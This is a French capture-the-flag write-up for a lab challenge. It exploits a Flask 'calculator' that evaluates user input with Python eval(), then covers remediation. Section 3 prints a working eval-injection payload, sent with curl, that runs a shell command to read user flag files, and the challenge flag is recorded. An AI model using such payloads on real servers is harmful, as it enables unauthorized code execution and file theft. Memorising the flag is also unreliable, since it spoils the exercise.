# Année 5739

| Champ | Valeur |
|---|---|
| Auteur principal | Ladji |
| Relu/reproduit par | <à compléter par ton coéquipier> |
| Difficulté / groupe | Facile / Injection |
| Cible | 10.10.0.24 |
| Date | 31/08/2026 |

## Résumé
Une appli web Flask (port 5739) proposait une "calculatrice" via un paramètre GET `calc`. Le calcul était évalué côté serveur avec la fonction Python `eval()`, qui exécute n'importe quel code Python et pas seulement des expressions mathématiques. En injectant un appel système Python, on exécute une commande arbitraire et on récupère le flag.

## 1. Reconnaissance
```bash
$ nmap -Pn -sV -sC -p- 10.10.0.24 -oN recon/annee_5739/nmap.txt
```
Port trouvé : 5739/tcp (Werkzeug/Flask Python 3.13.5).

## 2. Énumération
```bash
$ curl http://10.10.0.24:5739/
```
La page affiche un formulaire "Calculus" (ex. `24*60*60`) et un commentaire HTML révélateur : *"I don't really trust Tsukasa, so I left a backdoor here using the power of Python!"* — indice fort d'un `eval()` non sécurisé.

## 3. Exploitation
```bash
$ curl -G "http://10.10.0.24:5739/" --data-urlencode "calc=__import__('os').popen('cat /home/*/user.txt').read()"
```
Au lieu d'un calcul, on envoie du code Python qui exécute une commande système. Le résultat de `eval()` est directement affiché dans la page :

**Flag user** : `EPI{1_w1LL_s0lv3_p37R1F1C4710N}`

## 4. Élévation de privilèges
Non applicable : un seul flag "user" demandé.

## 5. Analyse de vulnérabilité

### Vulnérabilité : Injection de code Python via eval() (Code Injection)
- **Composant affecté** : endpoint `/` de l'appli Flask, paramètre GET `calc`, traité par `eval()`
- **Type / référence** : CWE-95 (Improper Neutralization of Directives in Dynamically Evaluated Code / Eval Injection), OWASP A03:2021 - Injection
- **Impact** : exécution de code Python arbitraire côté serveur, donc de commandes système (via `os`/`subprocess`)
- **Pourquoi c'est dangereux** : `eval()` sur une entrée utilisateur donne un accès quasi total à l'interpréteur Python du serveur — lecture de fichiers, exécution de commandes, exfiltration de données
- **Preuve d'exploitation** : voir section 3
- **Remédiation proposée** : ne jamais utiliser `eval()`/`exec()` sur une entrée utilisateur ; pour un vrai calculateur, utiliser une bibliothèque d'évaluation mathématique sécurisée (ex. `asteval`, ou un parseur d'expressions dédié qui n'exécute pas de code arbitraire)

## 6. Preuves
- `recon/annee_5739/nmap.txt`

## 7. Ce qu'on en retient
`eval()` sur une entrée utilisateur est une des injections de code les plus classiques et les plus dangereuses : dès qu'on voit une "calculatrice" ou un "interpréteur" côté serveur, c'est un signal d'alerte immédiat.
